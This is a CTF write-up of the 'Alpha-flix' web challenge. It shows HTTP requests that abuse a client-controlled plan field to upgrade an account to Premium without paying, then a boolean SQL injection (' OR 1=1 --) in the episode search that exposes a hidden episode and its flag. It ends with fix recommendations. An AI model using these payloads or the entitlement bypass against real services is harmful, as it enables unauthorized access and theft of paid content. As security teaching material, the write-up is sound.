# Alpha-flix — AlphaCTF Writeup

## Challenge

- **Name:** Alpha-flix
- **Category:** Web
- **Points:** 500
- **Solves at the time:** 0
- **Target:** `https://web-alpha-flix.challs.alphabit.club:9092`
- **Flag:** `Alphactf{D0nt_Y3ll_At_m3_N3tfl1x_D03s_1t_T00}`

## TL;DR

The application had two plan-related trust issues and a SQL injection in the
catalog search. By using the profile update endpoint to put the account on
**Plus**, the Premium upgrade endpoint could then be abused to make the account
**Premium**. With Premium access, a SQL injection in `/api/episodes/search`
revealed the ID of the hidden Episode 8. Requesting that episode returned the
flag in the `X-Flag` response header.

## Account created

For the exercise I created a temporary account:

- **Username:** `u737636699`
- **Email:** `u737636699@example.com`
- **Password:** `pass123`
- **Account ID:** `28`
- **Initial plan:** `free`

The username was generated from a timestamp, so it is intentionally random and
throwaway.

## Reconnaissance

The landing page was a small SPA. The main JavaScript bundle was at:

```text
/static/js/app.js
```

Reading the front-end code was immediately useful because the comments almost
described the intended bug:

```js
/* Cancel sends this endpoint a downgrade to Free. The handler trusts whatever
   plan the body names, which is the second half of the challenge. */
```

and:

```js
/* The profile form posts the plan it believes the account has, so the request
   always carries a `plan` field — and the server takes that field at face value. */
```

The API surface included:

```text
GET    /api/assets
GET    /api/me
GET    /api/episodes
GET    /api/episodes/search?title=...
GET    /api/episodes/<id>
POST   /api/register
POST   /api/login
POST   /api/logout
POST   /api/account/upgrade
PATCH  /api/account/update
```

The `/api/assets` manifest also had an interesting detail: episode artwork URLs
were present for episodes 1–7 and 9–10, but **episode 8 was missing**:

```json
"urls": {
  "1": "/assets/episodes/ep-01.jpg",
  "2": "/assets/episodes/ep-02.jpg",
  ...
  "7": "/assets/episodes/ep-07.jpg",
  "9": "/assets/episodes/ep-09.jpg",
  "10": "/assets/episodes/ep-10.jpg"
}
```

That strongly suggested Episode 8 was the hidden episode.

## What we tried

### 1. Normal account creation

Registering a normal account worked and returned a session cookie:

```http
POST /api/register
Content-Type: application/json

{"username":"u737636699","email":"u737636699@example.com","password":"pass123"}
```

Response:

```json
{"user":{"id":28,"username":"u737636699","email":"u737636699@example.com","plan":"free",...}}
```

The unauthenticated episode endpoints returned `401`, so an account was
required.

### 2. Trying to jump directly to Premium

The first obvious attempt was to send `plan: premium` directly to the profile
update endpoint:

```http
PATCH /api/account/update
Content-Type: application/json
Cookie: session=...

{"username":"u737636699","email":"u737636699@example.com","plan":"premium"}
```

That was rejected:

```json
{
  "error": "The Premium plan cannot be changed here. Add Plus first.",
  "fields": {"plan": "Premium is not available through this form."}
}
```

So the server did enforce a “Plus first” rule on that endpoint.

### 3. A small cookie/session detour

While testing `/api/account/upgrade` I briefly got:

```json
{"error":"Sign in first."}
```

This was not the challenge bug. The cookie jar had lost the session cookie
during the back-and-forth requests. After logging in again and passing the
`Cookie: session=...` header explicitly, the endpoint behaved consistently.

### 4. Adding Plus via the profile update endpoint

The profile update endpoint would still accept `plan: plus`:

```http
PATCH /api/account/update
Content-Type: application/json
Cookie: session=...

{"username":"u737636699","email":"u737636699@example.com","plan":"plus"}
```

Response:

```json
{"user":{"id":28,"username":"u737636699","plan":"plus",...}}
```

This was the first half of the exploit: the endpoint accepted a client-supplied
plan value.

### 5. Using the Premium upgrade endpoint

Once the account was actually on Plus, the Premium upgrade endpoint accepted
the upgrade:

```http
POST /api/account/upgrade
Content-Type: application/json
Cookie: session=...

{"plan":"premium"}
```

Response:

```json
{"user":{"id":28,"username":"u737636699","plan":"premium",...}}
```

The account was now Premium.

### 6. Looking at the Premium catalog

With Premium, `GET /api/episodes` returned nine episodes:

```text
Episode 1
Episode 2
...
Episode 7
Episode 9
Episode 10
```

Episode 8 was still absent, matching the missing artwork clue.

### 7. Finding the hidden episode ID

The search endpoint was supposed to be Plus-only. Interestingly, when the
account was Premium it returned:

```json
{"error":"Upgrade required."}
```

The server apparently checked specifically for `plan == "plus"`. So I moved the
account back to Plus with the same profile-update trick and used the search
endpoint.

A normal search for `Episode` returned only the nine visible episodes. A single
quote caused an error:

```http
GET /api/episodes/search?title='
```

```json
{"error":"Search failed."}
```

That suggested the title was being placed into the SQL query in an unsafe way.
A basic boolean injection returned the hidden episode:

```http
GET /api/episodes/search?title=Episode'%20OR%201=1%20--
```

Response included:

```json
{
  "id": "3fc9f638163740cea30f7631ede99d54",
  "title": "Episode 8"
}
```

The hidden episode ID was:

```text
3fc9f638163740cea30f7631ede99d54
```

### 8. Requesting the hidden episode

I upgraded the account back to Premium, then requested the hidden episode:

```http
HEAD /api/episodes/3fc9f638163740cea30f7631ede99d54
Cookie: session=...
```

The response was `200 OK` with:

```http
content-type: video/mp4
x-flag: Alphactf{D0nt_Y3ll_At_m3_N3tfl1x_D03s_1t_T00}
```

A ranged `GET` also worked and returned the same `X-Flag` header, so the flag
was available without downloading the whole video.

## Why it worked

There were three separate weaknesses:

1. **Mass assignment / client-controlled plan field**

   `PATCH /api/account/update` trusted the `plan` value sent by the client. This
   allowed the account to be moved to Plus without any payment flow.

2. **Weak Premium gate**

   `POST /api/account/upgrade` only checked that the account was currently on a
   paid plan, not that a legitimate purchase had happened. Once Plus was active,
   Premium could be selected directly.

3. **SQL injection in catalog search**

   The `title` parameter in `/api/episodes/search` was concatenated into the SQL
   query. Injecting `' OR 1=1 --` bypassed the normal filtering and exposed the
   hidden Episode 8 row.

The hidden episode itself was only hidden from the catalog listing. Once its ID
was known, a Premium account could request it directly and receive the flag in
the `X-Flag` header.

## Fix recommendations

- Never accept `plan` from a profile update request.
- Model plan changes as explicit server-side transitions with an allowlist.
- Verify payment/entitlement server-side before any upgrade.
- Use parameterized SQL queries for catalog search.
- Do not rely on client-side hiding for hidden content.
- Consider whether secrets such as flags should be delivered as content headers.

## Final flag

```text
Alphactf{D0nt_Y3ll_At_m3_N3tfl1x_D03s_1t_T00}
```
